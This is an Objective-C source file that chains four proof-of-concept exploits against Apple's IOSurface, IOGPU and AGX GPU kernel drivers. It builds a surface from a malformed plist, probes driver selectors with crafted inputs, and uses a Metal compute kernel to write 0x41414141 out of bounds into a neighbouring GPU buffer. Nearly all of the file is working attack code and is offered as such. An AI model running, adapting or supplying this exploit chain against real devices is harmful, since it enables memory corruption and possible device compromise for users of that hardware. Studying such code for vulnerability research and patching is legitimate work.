/* language: Objective-C, Natsuk1All runners — sequential chain of four PoCs */
#import "runners.h"
#import "logger.h"
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Metal/Metal.h>
#import <objc/message.h>
#import <mach/mach.h>
#import <string.h>
#import <stdlib.h>
#import <unistd.h>

#pragma mark - helpers

static uint32_t rd32(const void *p) { uint32_t v; memcpy(&v, p, 4); return v; }
static uint64_t rd64(const void *p) { uint64_t v; memcpy(&v, p, 8); return v; }

static NSString *f1_xml(void)
{
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
    "<plist version=\"1.0\"><dict>"
    "<key>IOSurfaceWidth</key><integer>64</integer>"
    "<key>IOSurfaceHeight</key><integer>64</integer>"
    "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
    "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
    "<key>IOSurfaceSliceCount</key><integer>4</integer>"
    "<key>IOSurfacePlaneInfo</key><array><dict>"
    "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
    "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
    "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
    "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
    "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
    "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>1073741824</integer>"
    "<key>IOSurfacePlaneCompressedTileWidth</key><integer>32</integer>"
    "<key>IOSurfacePlaneCompressedTileHeight</key><integer>32</integer>"
    "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
    "<key>IOSurfacePlaneBytesPerTileData</key><integer>4096</integer>"
    "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>8192</integer>"
    "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>0</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>0</integer>"
    "</dict></array></dict></plist>\n";
}

static uint32_t create_f1_sid(void)
{
    io_service_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                   IOServiceMatching("IOSurfaceRoot"));
    if (!svc) return 0;
    io_connect_t conn = 0;
    if (IOServiceOpen(svc, mach_task_self(), 0, &conn) != KERN_SUCCESS) {
        IOObjectRelease(svc);
        return 0;
    }
    IOObjectRelease(svc);
    NSString *xml = f1_xml();
    NSData *xd = [xml dataUsingEncoding:NSUTF8StringEncoding];
    NSMutableData *call = [xd mutableCopy];
    uint8_t nul = 0;
    [call appendBytes:&nul length:1];
    uint8_t out[0xc68];
    memset(out, 0, sizeof out);
    uint64_t sc[1] = {0};
    size_t outSize = sizeof out;
    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, call.bytes, call.length,
                                           NULL, NULL, out, &outSize);
    uint32_t sid = outSize >= 0x1c ? rd32(out + 0x18) : 0;
    log_write(@"F1 surface sel0=0x%x sid=%u out=0x%zx", kr, sid, outSize);
    IOServiceClose(conn);
    return (kr == KERN_SUCCESS) ? sid : 0;
}

#pragma mark - 1 GPUSubmit (IOGPU sel6/14/24/12/25)

static int sel_call(io_connect_t uc, unsigned sel,
                    const unsigned long long *si, unsigned nsc,
                    void *st, size_t stsz,
                    unsigned long long *so, unsigned nsout)
{
    uint32_t ns = nsout;
    size_t szs = 0;
    return (int)IOConnectCallMethod(uc, sel, si, nsc, st, stsz, so, &ns, 0, &szs);
}

static void run_gpusubmit(void)
{
    log_write(@"=== [1/4] GPUSubmit ===");
    io_service_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                   IOServiceMatching("IOGPU"));
    if (!svc) { log_write(@"[-] no IOGPU"); return; }
    io_connect_t uc = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &uc);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS || !uc) { log_write(@"[-] open 0x%x", kr); return; }

    vm_address_t dpage = 0;
    if (vm_allocate(mach_task_self(), &dpage, 0x4000, 1) != 0) {
        log_write(@"[-] vm fail"); IOServiceClose(uc); return;
    }
    unsigned char *desc = (unsigned char *)dpage;
    unsigned char obuf[0x10], dout[0x10], rc[0x10];
    memset(desc, 0, 0x408);

    /* sel6 */
    {
        uint32_t nso = 0; size_t osz = 0x10; memset(obuf, 0, 0x10);
        int k = (int)IOConnectCallMethod(uc, 6, 0, 0, desc, 0x408, 0, &nso, obuf, &osz);
        unsigned qslot = rd32(obuf + 0);
        log_write(@"sel6 kr=%x q=%u", (unsigned)k, qslot);

        /* sel14 */
        unsigned long long si14[2] = {0x1000, 8};
        nso = 0; osz = 0x10; memset(dout, 0, 0x10);
        k = (int)IOConnectCallMethod(uc, 14, si14, 2, 0, 0, 0, &nso, dout, &osz);
        unsigned dslot = rd32(dout + 8);
        log_write(@"sel14 kr=%x h=%x slot=%u", (unsigned)k, rd32(dout), dslot);
        if (k != 0) { IOServiceClose(uc); return; }

        /* sel24 */
        unsigned long long si24[2] = { qslot, dslot };
        k = sel_call(uc, 24, si24, 2, 0, 0, 0, 0);
        log_write(@"sel24 kr=%x", (unsigned)k);

        /* sel12 types 0..3 */
        unsigned ids[4] = {0};
        for (int t = 0; t <= 3; t++) {
            unsigned long long si12[2] = { 0x1000, (unsigned)t };
            memset(rc, 0xcc, 0x10);
            uint32_t got = 0; size_t sz = 0x10;
            k = (int)IOConnectCallMethod(uc, 12, si12, 2, 0, 0, 0, &got, rc, &sz);
            ids[t] = (k == 0) ? rd32(rc + 12) : 0;
            log_write(@"sel12 t=%d kr=%x id=%u", t, (unsigned)k, ids[t]);
        }
        if (!ids[0]) { IOServiceClose(uc); return; }

        /* sel25 matrix */
        struct { unsigned a,b,c,att; unsigned long long a10,a18; const char *tag; } tests[] = {
            {0,0,0,0, 0,0, "C0"},
            {ids[0],ids[0],0,0, 0,0, "A1"},
            {ids[0],ids[0],0,ids[0], 0,0, "A2"},
            {ids[0],ids[0],ids[0],0, 0,0, "A3"},
            {ids[0],ids[0],0,0, 0,0x10, "A4"},
            {ids[0],ids[0],0,0, 0,(unsigned long long)desc, "A5"},
            {ids[0],ids[0],0,0, 0x10,0, "A6"},
            {ids[0],ids[0],0,0, (unsigned long long)desc,0, "A7"},
            {ids[0],ids[1],0,0, 0,0, "A8"},
        };
        for (size_t i = 0; i < sizeof(tests)/sizeof(tests[0]); i++) {
            if (i == 8 && !ids[1]) continue;
            unsigned char ents[0x40]; memset(ents, 0, sizeof ents);
            *(unsigned *)(ents+0) = tests[i].a;
            *(unsigned *)(ents+4) = tests[i].b;
            *(unsigned *)(ents+8) = tests[i].c;
            *(unsigned long long *)(ents+0x10) = tests[i].a10;
            *(unsigned long long *)(ents+0x18) = tests[i].a18;
            *(unsigned *)(ents+0x20) = tests[i].att;
            unsigned long long si[4] = { qslot, 0, 1, 0x40 };
            unsigned long long so[2] = { 0xdeadbeef, 0 };
            k = sel_call(uc, 25, si, 4, ents, 0x40, so, 1);
            log_write(@"sel25 %s a=%u b=%u kr=%x status=%llx",
                      [NSString stringWithUTF8String:tests[i].tag],
                      tests[i].a, tests[i].b, (unsigned)k, so[0]);
        }
    }
    IOServiceClose(uc);
    log_write(@"=== GPUSubmit done ===");
}

#pragma mark - 2 AGX reconnect (FastPoC)

static void run_reconnect(void)
{
    log_write(@"=== [2/4] AGX reconnect ===");
    uint32_t sid = create_f1_sid();
    if (!sid) { log_write(@"[-] F1 surface fail"); return; }
    for (int i = 0; i < 16; i++) {
        const char *names[] = { "AGXAcceleratorG14P", "AGXAcceleratorG18P", "AGXAcceleratorG13P", NULL };
        io_service_t svc = 0;
        for (int n = 0; names[n]; n++) {
            svc = IOServiceGetMatchingService(kIOMasterPortDefault, IOServiceMatching(names[n]));
            if (svc) break;
        }
        io_connect_t ac = 0;
        if (svc) {
            IOServiceOpen(svc, mach_task_self(), 1, &ac);
            IOObjectRelease(svc);
        }
        if (!ac) { log_write(@"cycle[%d] open fail", i); break; }
        uint8_t in[0x100]; memset(in, 0, sizeof in);
        *(uint32_t *)(in+0) = 0x82;
        *(uint32_t *)(in+0x38) = sid;
        uint8_t out[0x1000]; memset(out, 0, sizeof out);
        size_t osz = sizeof out;
        kern_return_t kr = IOConnectCallMethod(ac, 8, NULL, 0, in, sizeof in, NULL, NULL, out, &osz);
        uint64_t va = osz >= 8 ? rd64(out) : 0;
        uint64_t len = osz >= 0x30 ? rd64(out+0x28) : 0;
        log_write(@"cycle[%d] sel8=0x%x va=0x%llx len=0x%llx", i, kr, va, len);
        IOServiceClose(ac);
        usleep(30000);
    }
    log_write(@"=== reconnect done ===");
}

#pragma mark - 3 F1 AGX + Metal OOB proof (compact)

static uint64_t gpu_address(id obj)
{
    SEL sel = NSSelectorFromString(@"gpuAddress");
    if (!obj || ![obj respondsToSelector:sel]) return 0;
    return ((uint64_t (*)(id, SEL))objc_msgSend)(obj, sel);
}

static void run_f1oob(void)
{
    log_write(@"=== [3/4] F1OOB AGX+Metal ===");
    uint32_t sid = create_f1_sid();
    if (!sid) { log_write(@"[-] F1 fail"); return; }
    IOSurfaceRef surf = IOSurfaceLookup(sid);
    log_write(@"surf=%p sid=%u", surf, sid);

    const char *names[] = { "AGXAcceleratorG14P", "AGXAcceleratorG18P", "AGXAcceleratorG13P", NULL };
    io_service_t agx = 0;
    for (int n = 0; names[n]; n++) {
        agx = IOServiceGetMatchingService(kIOMasterPortDefault, IOServiceMatching(names[n]));
        if (agx) { log_write(@"AGX=%s", [NSString stringWithUTF8String:names[n]]); break; }
    }
    if (!agx) { log_write(@"[-] no AGX"); return; }
    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    IOObjectRelease(agx);
    if (kr != KERN_SUCCESS) { log_write(@"[-] AGX open 0x%x", kr); return; }

    uint8_t in[0x100]; memset(in, 0, sizeof in);
    *(uint32_t *)(in+0) = 0x82;
    *(uint32_t *)(in+0x38) = sid;
    uint8_t out[0x1000]; memset(out, 0, sizeof out);
    size_t osz = sizeof out;
    kr = IOConnectCallMethod(ac, 8, NULL, 0, in, sizeof in, NULL, NULL, out, &osz);
    uint64_t ga = rd64(out);
    uint64_t span = osz >= 0x30 ? rd64(out+0x28) : 0;
    log_write(@"sel8=0x%x gpuVA=0x%llx span=0x%llx", kr, ga, span);

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev || !surf) {
        log_write(@"[-] metal/surf missing");
        IOServiceClose(ac);
        return;
    }
    void *base = IOSurfaceGetBaseAddress(surf);
    size_t alloc = IOSurfaceGetAllocSize(surf);
    log_write(@"metal base=%p alloc=0x%zx", base, alloc);
    if (!base || alloc < 0x10000) { IOServiceClose(ac); return; }

    id<MTLBuffer> f1buf = [dev newBufferWithBytesNoCopy:base length:0x10000
                                                options:MTLResourceStorageModeShared deallocator:nil];
    uint64_t f1ga = gpu_address(f1buf);
    for (int i = 0; i < 6; i++)
        (void)[dev newBufferWithLength:0x10000 options:MTLResourceStorageModeShared];
    id<MTLBuffer> victim = [dev newBufferWithLength:0x10000 options:MTLResourceStorageModeShared];
    if (victim.contents) {
        for (size_t o = 0; o + 4 <= 0x10000; o += 4)
            *(uint32_t *)((uint8_t *)victim.contents + o) = 0x42424242u;
    }
    uint64_t vga = gpu_address(victim);
    log_write(@"f1ga=0x%llx vga=0x%llx delta=0x%llx inSpan=%s",
              f1ga, vga, (vga > f1ga) ? (vga - f1ga) : 0,
              (vga > f1ga && (vga - f1ga) < span) ? "yes" : "no");

    if (f1ga && vga && vga > f1ga) {
        NSString *src =
            @"#include <metal_stdlib>\nusing namespace metal;\n"
            "kernel void wr64(device ulong *buf [[buffer(0)]],\n"
            "  constant long &delta [[buffer(1)]], constant ulong &val [[buffer(2)]]) {\n"
            "  buf[delta / 8] = val;\n}\n";
        NSError *err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
        id<MTLFunction> fn = lib ? [lib newFunctionWithName:@"wr64"] : nil;
        id<MTLComputePipelineState> pso = fn ? [dev newComputePipelineStateWithFunction:fn error:&err] : nil;
        if (pso) {
            id<MTLCommandQueue> q = [dev newCommandQueue];
            id<MTLCommandBuffer> cb = [q commandBuffer];
            id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
            [enc setComputePipelineState:pso];
            [enc setBuffer:f1buf offset:0 atIndex:0];
            long delta = (long)(vga - f1ga);
            uint64_t val = 0x4141414141414141ULL;
            [enc setBytes:&delta length:sizeof(delta) atIndex:1];
            [enc setBytes:&val length:sizeof(val) atIndex:2];
            [enc dispatchThreadgroups:MTLSizeMake(1,1,1) threadsPerThreadgroup:MTLSizeMake(1,1,1)];
            [enc endEncoding];
            [cb commit];
            [cb waitUntilCompleted];
            uint32_t got = victim.contents ? *(uint32_t *)victim.contents : 0;
            log_write(@"metal write done victim[0]=0x%x (want 0x41414141)", got);
        } else {
            log_write(@"metal pso fail: %@", err);
        }
    }
    IOServiceClose(ac);
    log_write(@"=== F1OOB done ===");
}

#pragma mark - 4 XML / IOGPU targeted probes (finite, not infinite fuzz)

static void run_xml_target(void)
{
    log_write(@"=== [4/4] XML/IOGPU target probes ===");
    /* quick IOSurfaceRoot sel0 with normal + F1 xml */
    io_service_t root = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                    IOServiceMatching("IOSurfaceRoot"));
    if (!root) { log_write(@"[-] no IOSurfaceRoot"); return; }
    io_connect_t conn = 0;
    if (IOServiceOpen(root, mach_task_self(), 0, &conn) != KERN_SUCCESS) {
        IOObjectRelease(root);
        log_write(@"[-] root open fail");
        return;
    }
    IOObjectRelease(root);

    NSString *normal =
        @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
        "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
        "<plist version=\"1.0\"><dict>"
        "<key>IOSurfaceWidth</key><integer>64</integer>"
        "<key>IOSurfaceHeight</key><integer>64</integer>"
        "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
        "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
        "</dict></plist>\n";
    for (int pass = 0; pass < 2; pass++) {
        NSString *xml = pass == 0 ? normal : f1_xml();
        NSData *xd = [xml dataUsingEncoding:NSUTF8StringEncoding];
        NSMutableData *call = [xd mutableCopy];
        uint8_t nul = 0; [call appendBytes:&nul length:1];
        uint8_t out[0xc68]; memset(out, 0, sizeof out);
        uint64_t sc[1] = {0};
        size_t osz = sizeof out;
        kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, call.bytes, call.length,
                                               NULL, NULL, out, &osz);
        uint32_t sid = osz >= 0x1c ? rd32(out + 0x18) : 0;
        log_write(@"xml[%d] kr=0x%x sid=%u out=0x%zx", pass, kr, sid, osz);
    }

    /* AGXAccelerator sel table smoke: open + sel8 baseline */
    const char *names[] = { "AGXAcceleratorG14P", "AGXAcceleratorG18P", NULL };
    for (int n = 0; names[n]; n++) {
        io_service_t svc = IOServiceGetMatchingService(kIOMasterPortDefault, IOServiceMatching(names[n]));
        if (!svc) continue;
        io_connect_t ac = 0;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &ac);
        IOObjectRelease(svc);
        log_write(@"%s open=0x%x conn=0x%x", [NSString stringWithUTF8String:names[n]], kr, ac);
        if (ac) IOServiceClose(ac);
    }
    IOServiceClose(conn);
    log_write(@"=== XML target done ===");
}

void run_all(void)
{
    log_start();
    log_write(@"Natsuk1All — sequential run");
    log_write(@"log: %@", log_path());
    run_gpusubmit();
    run_reconnect();
    run_f1oob();
    run_xml_target();
    log_write(@"=== ALL DONE ===");
    log_write(@"full log: %@", log_path());
}
